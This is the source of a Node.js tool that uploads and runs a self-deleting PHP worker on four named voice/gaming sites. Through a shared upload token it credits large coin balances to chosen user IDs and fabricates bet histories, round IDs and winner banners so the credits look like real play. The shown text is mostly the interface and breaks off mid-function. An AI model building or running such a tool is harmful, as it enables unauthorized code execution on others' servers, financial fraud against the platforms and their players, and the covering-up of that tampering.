/* Fairy Star — local game-coins & state management tool.
   Run:  node tool.mjs      then open http://127.0.0.1:8791
   Each run uploads a one-shot PHP worker, executes it, and the worker deletes
   itself. Nothing stays on the server. */
import http from 'node:http';
import { readFileSync } from 'node:fs';
import { randomBytes } from 'node:crypto';
import { fileURLToPath } from 'node:url';
import path from 'node:path';

const NODE_MAJOR = Number(process.versions.node.split('.')[0]);
if (NODE_MAJOR < 18) {
  console.error('Node.js 18 or newer is required (Termux: pkg install nodejs).');
  process.exit(1);
}

const SERVERS = {
  fairystar: {
    id: 'fairystar',
    label: 'Fairy Star',
    domain: 'fairystarvoice.online',
    baseUrl: 'https://fairystarvoice.online',
    defaultUid: '90073882',
  },
  sukoonstar: {
    id: 'sukoonstar',
    label: 'Sukoon Star',
    domain: 'sukoonstar.online',
    baseUrl: 'https://sukoonstar.online',
    defaultUid: '10039044',
  },
  bigstar: {
    id: 'bigstar',
    label: 'Big Star',
    domain: 'bigstarvoice.online',
    baseUrl: 'https://bigstarvoice.online',
    defaultUid: '',
  },
  kingstar: {
    id: 'kingstar',
    label: 'King Star',
    domain: 'kingstarvoice.online',
    baseUrl: 'https://kingstarvoice.online',
    defaultUid: '80086938',
  },
};

function resolveServer(keyOrDomain) {
  const raw = String(keyOrDomain || process.env.TARGET_SERVER || 'fairystar').trim().toLowerCase();
  for (const s of Object.values(SERVERS)) {
    if (s.id === raw || s.domain === raw || s.baseUrl.toLowerCase() === raw.replace(/\/+$/, '')) {
      return s;
    }
  }
  return SERVERS.fairystar;
}

const DEFAULT_SERVER = resolveServer();
const PORT = Number(process.env.PORT || 8791);
const HOST = process.env.HOST || '127.0.0.1';
const HERE = path.dirname(fileURLToPath(import.meta.url));

const GAMES_RAW = [
  // 31 Authentic LeaderCC Games (IDs 101–131) — relative paths resolve to selected server domain
  ["101", "Bejeweled", "/assets/games/leadercc/1.png", "leadercc"],
  ["102", "Monkey Wheel", "/assets/games/leadercc/2.png", "leadercc"],
  ["103", "Piramid Cleopatra", "/assets/games/leadercc/3.png", "leadercc"],
  ["104", "Roulette", "/assets/games/leadercc/4.png", "leadercc"],
  ["105", "RedHotChill", "/assets/games/leadercc/5.png", "leadercc"],
  ["106", "Speed Racing", "/assets/games/leadercc/6.png", "leadercc"],
  ["107", "RacingCar", "/assets/games/leadercc/7.png", "leadercc"],
  ["108", "RedLion", "/assets/games/leadercc/8.png", "leadercc"],
  ["109", "Mr Rich", "/assets/games/leadercc/9.png", "leadercc"],
  ["110", "Fruit 77 Fiesta", "/assets/games/leadercc/10.png", "leadercc"],
  ["111", "GreedyStar", "/assets/games/leadercc/11.png", "leadercc"],
  ["112", "GatesOfOlympus", "/assets/games/leadercc/12.png", "leadercc"],
  ["113", "3 Wise Kingdoms 2", "/assets/games/leadercc/13.png", "leadercc"],
  ["114", "Arabic Restaurant", "/assets/games/leadercc/14.png", "leadercc"],
  ["115", "Gold Nugget Rush", "/assets/games/leadercc/15.png", "leadercc"],
  ["116", "Greedy Lion", "/assets/games/leadercc/16.png", "leadercc"],
  ["117", "GREEDY BOX", "/assets/games/leadercc/17.png", "leadercc"],
  ["118", "Food Adventure", "/assets/games/leadercc/18.png", "leadercc"],
  ["119", "Fruit Party", "/assets/games/leadercc/19.png", "leadercc"],
  ["120", "Lucky 77 2.0", "/assets/games/leadercc/120.png", "leadercc"],
  ["121", "Ferris Wheel of Fortune", "/assets/games/leadercc/121.png", "leadercc"],
  ["122", "Indian Teen Patti", "/assets/games/leadercc/122.png", "leadercc"],
  ["123", "Pizza Ferris Wheel", "/assets/games/leadercc/123.png", "leadercc"],
  ["124", "Deep Sea Treasure", "/assets/games/leadercc/124.png", "leadercc"],
  ["125", "Sweet Feast", "/assets/games/leadercc/125.png", "leadercc"],
  ["126", "Starlight Princess", "/assets/games/leadercc/126.png", "leadercc"],
  ["127", "Lamp of Infinity", "/assets/games/leadercc/127.png", "leadercc"],
  ["128", "GFP Wheel", "/assets/games/leadercc/128.png", "leadercc"],
  ["129", "Grassland Wheel", "/assets/games/leadercc/129.png", "leadercc"],
  ["130", "Forest Party", "/assets/games/leadercc/130.png", "leadercc"],
  ["131", "Lucky Fruit Slot", "/assets/games/leadercc/131.png", "leadercc"],

  // 52 Authentic HivePlay Games
  ["1026", "Bandito", "https://d2bd0pfu4eztx8.cloudfront.net/20260416/17763033747942290234f7f.png", "hiveplay"],
  ["1042", "LuckyMouse", "https://d1rbs2pv9iwt9o.cloudfront.net/20261117/1794885104849b821961bc6.png", "hiveplay"],
  ["866", "MoleHunt", "https://resource2026.hiveplaygame.com/icon/icon_866.png", "hiveplay"],
  ["845", "GreedyKing", "https://d2bd0pfu4eztx8.cloudfront.net/20260420/1776668984853cb231a85b1.png", "hiveplay"],
  ["851", "GreedyBanker", "https://d2bd0pfu4eztx8.cloudfront.net/20260703/1783068147269705130bd1d.png", "hiveplay"],
  ["1023", "LuckyPigPro", "https://d2bd0pfu4eztx8.cloudfront.net/20260423/17769154666992fa80c9a04.png", "hiveplay"],
  ["847", "Cat or Dog", "https://d2bd0pfu4eztx8.cloudfront.net/20260423/1776915162599ffbc52cb8d.png", "hiveplay"],
  ["853", "GreedyLion", "https://d2bd0pfu4eztx8.cloudfront.net/20260708/1783492250184e6d20b7761.png", "hiveplay"],
  ["846", "BountyRacing", "https://d2bd0pfu4eztx8.cloudfront.net/20260423/1776916282014aa9da9aa3e.png", "hiveplay"],
  ["854", "FootballCup", "https://d2bd0pfu4eztx8.cloudfront.net/20260819/1787131172191ace4fa9b1e.png", "hiveplay"],
  ["857", "GreedyCatKing", "https://d1rbs2pv9iwt9o.cloudfront.net/20260928/179055866379578c68379d6.png", "hiveplay"],
  ["1016", "Jamminjars", "https://d2bd0pfu4eztx8.cloudfront.net/20260512/17785785693249e49ac2bd3.png", "hiveplay"],
  ["858", "FruitParty2", "https://d21m5ftgp56sm9.cloudfront.net/20260930/179076271402280eefb5421.png", "hiveplay"],
  ["865", "Roulette", "https://d1rbs2pv9iwt9o.cloudfront.net/20261015/179202841149390c31925a7.png", "hiveplay"],
  ["1004", "StarlightPrincess", "https://d2bd0pfu4eztx8.cloudfront.net/20250820/1755682666283ee0ec4f4ac.png", "hiveplay"],
  ["1005", "GatesOfGatotkaca", "https://d2bd0pfu4eztx8.cloudfront.net/20250820/1755682689838e629d93ef5.png", "hiveplay"],
  ["860", "GreedyBaby2", "https://d1rbs2pv9iwt9o.cloudfront.net/20261015/179202844983821ed55abf0.png", "hiveplay"],
  ["1006", "Aztec", "https://d2bd0pfu4eztx8.cloudfront.net/20251226/1766743520441442b525a6d.png", "hiveplay"],
  ["864", "Teenpatti", "https://d1rbs2pv9iwt9o.cloudfront.net/20261023/17927337478481a291ef72f.png", "hiveplay"],
  ["859", "ForestParty2", "https://d1rbs2pv9iwt9o.cloudfront.net/20261023/17927337647579dcdf8d97b.png", "hiveplay"],
  ["1008", "MahjongWays", "https://d2bd0pfu4eztx8.cloudfront.net/20260330/1774861065266e9b2f828e0.png", "hiveplay"],
  ["855", "GreedyCat2", "https://d2bd0pfu4eztx8.cloudfront.net/20260911/1789120660774fa7f57bd30.png", "hiveplay"],
  ["1009", "MahjonWays2", "https://d2bd0pfu4eztx8.cloudfront.net/20260330/1774861108445df65f79536.png", "hiveplay"],
  ["1036", "JungleHunt", "https://d1rbs2pv9iwt9o.cloudfront.net/20261106/17939449200290852d4967a.png", "hiveplay"],
  ["1011", "SweetBonanza", "https://d2bd0pfu4eztx8.cloudfront.net/20260403/177520651058399d652539f.png", "hiveplay"],
  ["861", "GreedyFeast", "https://resource2026.hiveplaygame.com/icon/icon_861.png", "hiveplay"],
  ["1013", "SugarRush", "https://d2bd0pfu4eztx8.cloudfront.net/20251031/1761906655522eac63b2f5a.png", "hiveplay"],
  ["862", "BigEater", "https://d1rbs2pv9iwt9o.cloudfront.net/20261106/17939447534925fdee210d8.png", "hiveplay"],
  ["1014", "MonkeyKing", "https://d2bd0pfu4eztx8.cloudfront.net/20250820/17556827536300835603814.png", "hiveplay"],
  ["1041", "FortuneRabbit", "https://d1rbs2pv9iwt9o.cloudfront.net/20261106/17939493999667d0761cba3.png", "hiveplay"],
  ["1015", "SuperAce", "https://d2bd0pfu4eztx8.cloudfront.net/20260416/17763244166108c8f3f827d.png", "hiveplay"],
  ["1000", "KingOfOlympus", "https://d2bd0pfu4eztx8.cloudfront.net/20250820/17556825806565671233b0c.png", "hiveplay"],
  ["1017", "LuckyPig", "https://d2bd0pfu4eztx8.cloudfront.net/20250820/1755682609843e661837b7b.png", "hiveplay"],
  ["848", "FruitParty", "https://d2bd0pfu4eztx8.cloudfront.net/20260423/1776915806327bab501454b.png", "hiveplay"],
  ["1021", "MahjonWays3", "https://d2bd0pfu4eztx8.cloudfront.net/20260107/17677822598829c7511405a.png", "hiveplay"],
  ["1024", "BountyShowDown", "https://d2bd0pfu4eztx8.cloudfront.net/20260303/1772516941368bbf3f1c8db.png", "hiveplay"],
  ["1007", "CrazySeven", "https://d2bd0pfu4eztx8.cloudfront.net/20260520/17792606666612cc3769d1b.png", "hiveplay"],
  ["841", "DragonTiger", "https://d2bd0pfu4eztx8.cloudfront.net/20260625/178236620946457f4a36f02.png", "hiveplay"],
  ["1028", "FutebolFever", "https://d2bd0pfu4eztx8.cloudfront.net/20260512/1778572335773a41e6f9f88.png", "hiveplay"],
  ["1034", "CrazyGems", "https://d1rbs2pv9iwt9o.cloudfront.net/20260916/1789543141630e38ee83de1.png", "hiveplay"],
  ["831", "Zeus", "https://d2bd0pfu4eztx8.cloudfront.net/20260520/17792606478132cc3769d1b.png", "hiveplay"],
  ["867", "Greedy Star", "https://d1rbs2pv9iwt9o.cloudfront.net/20261126/1795662293854f5b498b85e.png", "hiveplay"],
  ["1027", "Poseidon", "https://d2bd0pfu4eztx8.cloudfront.net/20260520/17792606220182cc3769d1b.png", "hiveplay"],
  ["830", "LuckyStar", "https://d2bd0pfu4eztx8.cloudfront.net/20260609/1780991825676696078df74.png", "hiveplay"],
  ["1002", "FaFaFa", "https://d2bd0pfu4eztx8.cloudfront.net/20260609/178099184212936d39893ea.png", "hiveplay"],
  ["828", "AceOfWild", "https://d2bd0pfu4eztx8.cloudfront.net/20260609/178099185898982ffda02c1.png", "hiveplay"],
  ["1022", "ChickenCross", "https://d2bd0pfu4eztx8.cloudfront.net/20260612/1781270343567949e59e509.png", "hiveplay"],
  ["1030", "FortuneDragon", "https://d2bd0pfu4eztx8.cloudfront.net/20260616/17815794114579a6c46430a.jpg", "hiveplay"],
  ["1029", "GatesOfHades", "https://d2bd0pfu4eztx8.cloudfront.net/20260622/178211752232141fd7b3a33.png", "hiveplay"],
  ["1031", "ScratchCard", "https://d2bd0pfu4eztx8.cloudfront.net/20260706/1783333030006e505b47744.png", "hiveplay"],
  ["842", "Crash", "https://d2bd0pfu4eztx8.cloudfront.net/20260825/178763822478197206cd72e.png", "hiveplay"],
  ["1032", "FruitSlots", "https://d2bd0pfu4eztx8.cloudfront.net/20260901/17882448454416c15c6b28e.png", "hiveplay"],
  ["618", "HappyFishing", "https://d2bd0pfu4eztx8.cloudfront.net/20260903/178842924763514c3520575.png", "hiveplay"]
];

// Built-in list is only a fallback: the UI fetches the live catalogue from the
// selected server on load and on every server switch (/games).
const FALLBACK_GAMES = GAMES_RAW.map(([id, name, image, provider = 'leadercc']) => ({ id, name, image, provider }));

// Shared API token the app itself ships (used for the banner upload transport
// and user lookups). It is not a secret in this codebase.
const APP_API_TOKEN = 'mySuperSecretStaticToken123';

function page() {
  const gamesJson = JSON.stringify(FALLBACK_GAMES);
  const serversJson = JSON.stringify(SERVERS);
  const defaultServerId = DEFAULT_SERVER.id;
  return `<!doctype html><html><head><meta charset="utf-8"><title>Game Coins &amp; State Management</title>
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<style>
:root{--bg:#0f1419;--panel:#161c24;--line:#27313d;--text:#e6edf3;--muted:#8b98a5;--accent:#58a6ff;--ok:#3fb950;--bad:#f85149;--gold:#e3b341;--diamond:#38bdf8;--tag-lcc:#00b4d8;--tag-hp:#9d4edd}
*{box-sizing:border-box}
html{-webkit-text-size-adjust:100%}
body{margin:0;background:var(--bg);color:var(--text);font:15px/1.5 system-ui,Segoe UI,Roboto,sans-serif;padding:16px;padding-left:max(16px,env(safe-area-inset-left));padding-right:max(16px,env(safe-area-inset-right));padding-bottom:max(16px,env(safe-area-inset-bottom));overflow-x:hidden}
.wrap{max-width:980px;margin:0 auto}

/* Tool Header */
.tool-header{display:flex;justify-content:space-between;align-items:center;margin-bottom:14px;border-bottom:1px solid var(--line);padding-bottom:12px;flex-wrap:wrap;gap:12px}
.tool-title h1{font-size:clamp(1.15rem,4vw,1.4rem);line-height:1.25;margin:0 0 4px}
.tool-title p{color:var(--muted);font-size:13px;margin:0}
.server-box{display:flex;flex-direction:column;gap:4px;min-width:260px}
.server-row{display:flex;align-items:center;gap:8px}
.server-row select{min-height:38px;padding:6px 10px;font-size:13.5px;font-weight:600}
.srv-pill{font-size:11.5px;padding:3px 9px;border-radius:999px;border:1px solid var(--line);background:#0d1117;color:var(--muted);display:inline-flex;align-items:center;gap:6px;white-space:nowrap}
.srv-pill.ok{color:var(--ok);border-color:rgba(63,185,80,0.35);background:rgba(63,185,80,0.08)}
.srv-pill.warn{color:#f0b429;border-color:rgba(240,180,41,0.35);background:rgba(240,180,41,0.08)}
.srv-pill.bad{color:var(--bad);border-color:rgba(248,81,73,0.35);background:rgba(248,81,73,0.08)}

/* Wallet Status Ribbon */
.wallet-ribbon{display:grid;grid-template-columns:auto 1fr 1fr 1fr;gap:10px;background:var(--panel);border:1px solid var(--line);border-radius:10px;padding:12px;margin-bottom:16px;align-items:center}
.user-card{display:flex;align-items:center;gap:10px;padding-right:12px;border-right:1px solid var(--line)}
.user-avatar{width:42px;height:42px;border-radius:50%;object-fit:cover;background:#0d1117;border:2px solid var(--line)}
.user-info{display:flex;flex-direction:column;gap:2px}
.user-name{font-weight:700;font-size:14px;color:var(--text);overflow:hidden;text-overflow:ellipsis;white-space:nowrap;max-width:140px}
.user-meta{font-size:11px;color:var(--muted);display:flex;gap:4px;align-items:center}
.user-pill{background:#0d1117;border:1px solid var(--line);border-radius:10px;padding:1px 6px;font-family:monospace}
.stat-card{display:flex;flex-direction:column;gap:2px}
.stat-label{font-size:11px;color:var(--muted);text-transform:uppercase;letter-spacing:0.5px}
.stat-val{font-size:15px;font-weight:700;font-family:monospace}
.stat-val.gold{color:var(--gold)}
.stat-val.diamond{color:var(--diamond)}
.stat-val.lvl{color:#a78bfa}

/* Form Panel */
.panel{background:var(--panel);border:1px solid var(--line);border-radius:10px;padding:16px;margin-bottom:16px}
.grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(min(100%,170px),1fr));gap:12px}
label{display:block;font-size:12px;color:var(--muted);margin-bottom:4px;font-weight:600}
input,button,select{font:inherit;font-size:15px;background:#0d1117;color:var(--text);border:1px solid var(--line);border-radius:8px;padding:10px 12px;min-height:42px;width:100%}
input:focus,select:focus{border-color:var(--accent);outline:none}
button{background:var(--accent);color:#06121f;border:0;font-weight:700;cursor:pointer;transition:background .15s}
button:hover{opacity:.92}
button.secondary{background:#22303d;color:var(--text)}
button.secondary:hover{background:#2a3a49}
button.pill-btn{background:#161f28;color:var(--text);border:1px solid var(--line);border-radius:14px;font-size:12px;padding:3px 10px;min-height:auto;cursor:pointer;width:auto}
button.pill-btn:hover{border-color:var(--accent);color:var(--accent)}
button:disabled{opacity:.55;cursor:wait}

/* Round ID Box */
.round-box{grid-column:1/-1;background:#0d1117;border:1px solid var(--line);border-radius:8px;padding:12px}

/* Game Browser / Selection Grid */
#games{display:grid;grid-template-columns:repeat(auto-fill,minmax(min(100%,190px),1fr));gap:6px;max-height:min(44vh,300px);overflow:auto;-webkit-overflow-scrolling:touch;border:1px solid var(--line);border-radius:10px;padding:8px;margin-top:6px}
.g{display:flex;align-items:center;gap:8px;font-size:12.5px;padding:6px 8px;border-radius:6px;min-width:0;min-height:42px;line-height:1.3;cursor:pointer}
.g:hover{background:#1b2530}
.g input{width:18px;height:18px;flex:0 0 auto;accent-color:var(--accent)}
.g img{width:22px;height:22px;flex:0 0 auto;border-radius:4px;object-fit:cover;background:#222}
.g span{min-width:0;overflow-wrap:anywhere}
.badge{font-size:10px;padding:2px 5px;border-radius:4px;font-weight:600;display:inline-block;margin-right:4px}
.badge-lcc{background:rgba(0,180,216,0.18);color:var(--tag-lcc);border:1px solid rgba(0,180,216,0.35)}
.badge-hp{background:rgba(157,78,221,0.18);color:var(--tag-hp);border:1px solid rgba(157,78,221,0.35)}

.hint{color:var(--muted);font-size:12px}
.games-head{display:flex;justify-content:space-between;align-items:center;margin-top:14px;gap:10px;flex-wrap:wrap}
.games-head .filter-row{display:flex;gap:6px;flex:1 1 220px;max-width:360px}
.games-head .filter-row input{flex:1 1 auto;min-width:0}
.games-head .filter-row button{width:auto;flex:0 0 auto;min-width:54px}
.cat-tabs{display:flex;gap:4px;margin-top:4px}
.cat-tabs button{width:auto;padding:3px 10px;font-size:11px;border-radius:14px;min-height:auto}

.actions{display:flex;gap:10px;margin-top:14px;flex-wrap:wrap}
.actions button{width:auto;flex:1 1 200px;max-width:320px}
#out{margin-top:16px;white-space:pre-wrap;overflow-wrap:anywhere;overflow-x:auto;-webkit-overflow-scrolling:touch;background:var(--panel);border:1px solid var(--line);border-radius:10px;padding:14px;min-height:50px}
.ok{color:var(--ok)}.bad{color:var(--bad)}
table{border-collapse:collapse;width:100%;margin-top:10px;font-size:13px}
td,th{border-bottom:1px solid var(--line);padding:7px 8px;text-align:left;overflow-wrap:anywhere}
code{background:#0d1117;border:1px solid var(--line);border-radius:4px;padding:1px 5px;font-size:12px;font-family:monospace}

@media(max-width:768px){
  body{padding:12px}
  .wallet-ribbon{grid-template-columns:1fr 1fr}
  .user-card{border-right:none;grid-column:1/-1;border-bottom:1px solid var(--line);padding-bottom:10px}
  .grid{grid-template-columns:1fr;gap:10px}
  #games{grid-template-columns:1fr;max-height:44vh}
  .games-head{align-items:stretch}
  .games-head .filter-row{max-width:none}
  .games-head .filter-row button{width:auto;min-width:64px;flex:0 0 auto}
  .actions{flex-direction:column}
  .actions button{width:100%;max-width:none}
  table{display:block;overflow-x:auto}
}
</style></head><body><div class="wrap">

<!-- App Header -->
<div class="tool-header">
  <div class="tool-title">
    <h1><span>🎮</span> <span id="brandTitle">Fairy Star</span> — Game Coins &amp; State Management</h1>
    <p>Processes authentic gameplay states, single/multi bets, and custom round IDs directly into <code id="activeDomainBadge">fairystarvoice.online</code></p>
  </div>
  <div class="server-box">
    <label for="serverSelect" style="margin:0;font-size:11px">Target Server Environment</label>
    <div class="server-row">
      <select id="serverSelect" onchange="switchServer()">
        <option value="fairystar">Fairy Star (fairystarvoice.online)</option>
        <option value="sukoonstar">Sukoon Star (sukoonstar.online)</option>
        <option value="bigstar">Big Star (bigstarvoice.online)</option>
        <option value="kingstar">King Star (kingstarvoice.online)</option>
      </select>
      <span id="serverStatusBadge" class="srv-pill" onclick="recheckStatus()" title="Tap to re-check" style="cursor:pointer">Checking...</span>
    </div>
  </div>
</div>

<!-- Real-Time Wallet Status Ribbon -->
<div class="wallet-ribbon">
  <div class="user-card">
    <img id="uAvatar" class="user-avatar" src="https://fairystarvoice.online/uploads/profiles/default.png" alt="">
    <div class="user-info">
      <div class="user-name" id="uName">Loading...</div>
      <div class="user-meta">
        <span class="user-pill" id="uIdBadge">ID: —</span>
        <span class="user-pill" id="uCountryBadge">—</span>
      </div>
    </div>
  </div>
  <div class="stat-card">
    <div class="stat-label">🟡 Gold Balance</div>
    <div class="stat-val gold" id="uGold">0.00</div>
  </div>
  <div class="stat-card">
    <div class="stat-label">💎 Diamond Balance</div>
    <div class="stat-val diamond" id="uDiamond">0.00</div>
  </div>
  <div class="stat-card">
    <div class="stat-label">🏆 Game Level</div>
    <div class="stat-val lvl" id="uLvl">Lvl 0 (0)</div>
  </div>
</div>

<!-- Main Game Management Form -->
<div class="panel">
<div class="grid">
  <div>
    <label>User ID</label>
    <div style="display:flex;gap:6px">
      <input id="uid" value="90073882" placeholder="90073882" inputmode="numeric" onchange="refreshWallet()">
      <button type="button" class="secondary" style="width:auto;flex:0 0 auto;padding:0 12px" onclick="refreshWallet()">Load</button>
    </div>
  </div>
  <div><label id="amountLabel">Coins to earn (net)</label><input id="amount" placeholder="5000000" inputmode="numeric"></div>
  <div><label>Quick Coin Preset</label><select id="amountPreset" onchange="applyAmountPreset()">
    <option value="">-- Choose preset or type --</option>
    <option value="50000">50,000</option>
    <option value="100000">100,000</option>
    <option value="200000">200,000</option>
    <option value="500000">500,000</option>
    <option value="750000">750,000 (Greedy Lion match)</option>
    <option value="1000000">1,000,000 (1M)</option>
    <option value="2000000">2,000,000 (2M)</option>
    <option value="3894500">3,894,500 (Matches recent play)</option>
    <option value="5000000">5,000,000 (5M)</option>
    <option value="10000000">10,000,000 (10M)</option>
    <option value="20000000">20,000,000 (20M)</option>
    <option value="50000000">50,000,000 (50M)</option>
  </select></div>

  <!-- Custom Mobile Game Round ID Input -->
  <div class="round-box">
    <label style="color:var(--accent);display:flex;justify-content:space-between;align-items:center">
      <span>🎯 Game Round ID (Mobile Screen Number)</span>
      <span class="hint" style="color:var(--muted)">Optional: Leave blank for auto round number</span>
    </label>
    <div style="display:flex;gap:8px">
      <input id="round_id" placeholder="e.g. 796, 674, 812 (as shown on mobile game screen)" style="font-family:monospace;font-size:15px;font-weight:700">
      <button type="button" class="secondary" style="width:auto;flex:0 0 auto" onclick="document.getElementById('round_id').value=''">Clear</button>
    </div>
    <div style="display:flex;gap:6px;margin-top:8px;align-items:center;flex-wrap:wrap">
      <span class="hint" style="margin-right:4px">Quick Round Presets:</span>
      <button type="button" class="pill-btn" onclick="quickSetRound('796', '102')">796 (Monkey Wheel)</button>
      <button type="button" class="pill-btn" onclick="quickSetRound('674', '116')">674 (Greedy Lion)</button>
      <button type="button" class="pill-btn" onclick="quickSetRound('812', '110')">812 (Fruit 77)</button>
      <button type="button" class="pill-btn" onclick="quickSetRound('540', '107')">540 (RacingCar)</button>
      <span class="hint" style="margin-left:auto">Internal 32-char Order ID generated automatically</span>
    </div>
  </div>

  <div id="stakeWrap"><label>Realistic Bet Stake / Round</label><select id="stake_per_round">
    <option value="0">Auto Realistic (Balance-paced)</option>
    <option value="10000">10,000 / round</option>
    <option value="20000">20,000 / round</option>
    <option value="50000">50,000 / round</option>
    <option value="100000" selected>100,000 / round (Standard)</option>
    <option value="200000">200,000 / round</option>
    <option value="500000">500,000 / round</option>
  </select></div>

  <div><label>Bet mode</label><select id="mode" onchange="toggleMode()">
    <option value="multi">Multi-round history</option>
    <option value="single">Single bet</option>
  </select></div>

  <div id="singleGameWrap" style="display:none"><label>Single-bet game</label>
    <select id="singleGame"></select></div>
  <div id="singleResultWrap" style="display:none"><label>Single-bet result</label>
    <select id="singleResult"><option value="win">Win</option><option value="loss">Loss</option></select></div>

  <div id="roundsWrap"><label>Rounds (4–40)</label><input id="rounds" value="10" inputmode="numeric"></div>
  <div><label>Room ID (optional)</label><input id="room" placeholder="0" inputmode="numeric"></div>

  <div><label>Winner banner</label><select id="bmode">
    <option value="auto">Auto (50k rule)</option>
    <option value="always">Always (even below 50k)</option>
    <option value="off">Off</option>
  </select></div>
  <div><label>Max banners</label><select id="bmax">
    <option value="1">1</option><option value="2">2</option><option value="3">3</option>
  </select></div>
  <div><label>Which win</label><select id="bpick">
    <option value="biggest">Biggest win</option>
    <option value="first">First win</option>
    <option value="all">Every win (up to max)</option>
  </select></div>
</div>

<div id="gamesHeader" class="games-head">
  <div>
    <label style="margin:0">Games used for the record (<span id="catTotal">0</span>)
      <span id="gamesSource" class="srv-pill" style="margin-left:6px">built-in</span>
    </label>
    <div class="cat-tabs" id="catTabs"></div>
  </div>
  <div class="filter-row">
    <input id="filter" placeholder="filter games" aria-label="Filter games" oninput="renderGames()">
    <button type="button" class="secondary" onclick="loadLiveGames(true)">refresh</button>
    <button type="button" class="secondary" onclick="selAll(true)">all</button>
    <button type="button" class="secondary" onclick="selAll(false)">none</button>
  </div>
</div>
<div id="games"></div>
<p class="hint" id="count">0 selected</p>

<div class="actions">
  <button id="go" onclick="run()">⚡ Create Game State &amp; Send Coins</button>
  <button type="button" class="secondary" onclick="openUi()">Open server UI (browser form)</button>
  <button type="button" class="secondary" onclick="delUi()">Delete server file</button>
</div>
<div id="uiout" class="hint" style="margin-top:10px"></div>
<div id="out" aria-live="polite">Ready.</div>
</div>

<script>
const SERVERS = ${serversJson};
let GAMES = ${gamesJson};
let GAMES_META = { source: 'built-in', count: GAMES.length };
let currentServer = localStorage.getItem('gc_active_server') || '${defaultServerId}';
if (!SERVERS[currentServer]) currentServer = '${defaultServerId}';
let selected = new Set();
let currentCat = 'all';

function activeServer(){
  return SERVERS[currentServer] || SERVERS.fairystar;
}

function resolveImg(img){
  if(!img) return activeServer().baseUrl + '/uploads/profiles/default.png';
  if(img.startsWith('http://') || img.startsWith('https://')) return img;
  return activeServer().baseUrl + (img.startsWith('/') ? '' : '/') + img;
}

function saveServerUid(serverId, uid){
  try {
    const map = JSON.parse(localStorage.getItem('gc_server_uids') || '{}');
    map[serverId] = uid;
    localStorage.setItem('gc_server_uids', JSON.stringify(map));
  } catch {}
}

function loadServerUid(serverId){
  try {
    const map = JSON.parse(localStorage.getItem('gc_server_uids') || '{}');
    if (typeof map[serverId] === 'string') return map[serverId];
  } catch {}
  return SERVERS[serverId]?.defaultUid ?? '';
}

function resetWalletRibbon(msg){
  document.getElementById('uAvatar').src = activeServer().baseUrl + '/uploads/profiles/default.png';
  document.getElementById('uName').textContent = msg || 'No account loaded';
  const uidVal = document.getElementById('uid').value.trim();
  document.getElementById('uIdBadge').textContent = 'ID: ' + (uidVal || '—');
  document.getElementById('uCountryBadge').textContent = '—';
  document.getElementById('uGold').textContent = '0.00';
  document.getElementById('uDiamond').textContent = '0.00';
  document.getElementById('uLvl').textContent = 'Lvl 0 (0)';
}

function updateServerHeader(){
  const srv = activeServer();
  document.getElementById('serverSelect').value = srv.id;
  document.getElementById('brandTitle').textContent = srv.label;
  document.getElementById('activeDomainBadge').textContent = srv.domain;
  document.title = srv.label + ' — Game Coins & State Management';
}

let statusBusy = false;

async function checkServerStatus(quick){
  if (statusBusy) return;
  statusBusy = true;
  const badge = document.getElementById('serverStatusBadge');
  // Keep the fast result visible while the slower worker probe runs.
  if (quick || !badge.textContent || badge.textContent === 'Checking...') {
    badge.className = 'srv-pill';
    badge.textContent = 'Checking...';
    badge.title = '';
  }
  try {
    const curUid = (document.getElementById('uid').value || '').trim();
    const qs = '/server_status?server=' + encodeURIComponent(currentServer) +
               '&uid=' + encodeURIComponent(curUid) + (quick ? '&quick=1' : '');
    const r = await fetch(qs);
    const d = await r.json();
    if (d.api_ok && d.upload_ok) {
      badge.className = 'srv-pill ok';
      badge.textContent = 'Online · worker OK';
      badge.title = 'API and one-shot worker both verified on ' + activeServer().domain;
    } else if (d.api_ok && d.quick) {
      badge.className = 'srv-pill warn';
      badge.textContent = 'API OK · worker…';
      badge.title = 'API reachable; testing the worker upload now';
    } else if (d.api_ok) {
      badge.className = 'srv-pill warn';
      badge.textContent = 'API OK · upload blocked';
      badge.title = d.upload_error || 'Worker upload failed';
    } else {
      badge.className = 'srv-pill bad';
      badge.textContent = 'Offline / unreachable';
      badge.title = (d.api_error || 'No response') + (d.upload_error ? ' | ' + d.upload_error : '');
    }
  } catch (e) {
    badge.className = 'srv-pill bad';
    badge.textContent = 'Status error';
    badge.title = String(e.message || e);
  } finally {
    statusBusy = false;
  }
}

function recheckStatus(){
  checkServerStatus(false);
}

function switchServer(){
  const prevUid = document.getElementById('uid').value.trim();
  saveServerUid(currentServer, prevUid);
  currentServer = document.getElementById('serverSelect').value;
  localStorage.setItem('gc_active_server', currentServer);
  lastUi = null;
  document.getElementById('uiout').textContent = '';
  const nextUid = loadServerUid(currentServer);
  document.getElementById('uid').value = nextUid;
  currentCat = 'all';
  updateServerHeader();
  renderGames();
  loadLiveGames(true);
  resetWalletRibbon(nextUid ? 'Loading account...' : 'Enter User ID for ' + activeServer().label);
  out('Switched server to <b>' + activeServer().label + '</b> (<code>' + activeServer().domain + '</code>).');
  checkServerStatus(true);
  loadLiveGames(true).then(() => checkServerStatus(false));
  if (nextUid) refreshWallet();
}

function setCategory(cat){
  currentCat = cat;
  renderGames();
}

const PROVIDER_SHORT = { leadercc: 'LCC', hiveplay: 'HP', wavegames: 'WG', fahswe: 'FS', sud: 'SUD' };
const PROVIDER_LABEL = { leadercc: 'LeaderCC', hiveplay: 'HivePlay', wavegames: 'WaveGames', fahswe: 'Fahswe', sud: 'SUD' };

function providerShort(p) { return PROVIDER_SHORT[p] || String(p || '?').slice(0, 3).toUpperCase(); }
function providerLabel(p) { return PROVIDER_LABEL[p] || p; }

function renderCatTabs(){
  const box = document.getElementById('catTabs');
  if(!box) return;
  const counts = {};
  GAMES.forEach(g => { counts[g.provider] = (counts[g.provider] || 0) + 1; });
  const order = ['all', 'leadercc', 'hiveplay', 'wavegames', 'fahswe', 'sud'].filter(p => p === 'all' || counts[p]);
  box.innerHTML = order.map(p => {
    const n = p === 'all' ? GAMES.length : counts[p];
    const cls = currentCat === p ? '' : 'secondary';
    const label = p === 'all' ? 'All' : providerLabel(p);
    return '<button type="button" class="' + cls + '" data-cat="' + p + '" onclick="setCategory(this.dataset.cat)">' + label + ' (' + n + ')</button>';
  }).join('');
  const total = document.getElementById('catTotal');
  if(total) total.textContent = GAMES.length;
}

function renderGames(){
  const f = (document.getElementById('filter').value || '').toLowerCase();
  const box = document.getElementById('games'); box.innerHTML='';
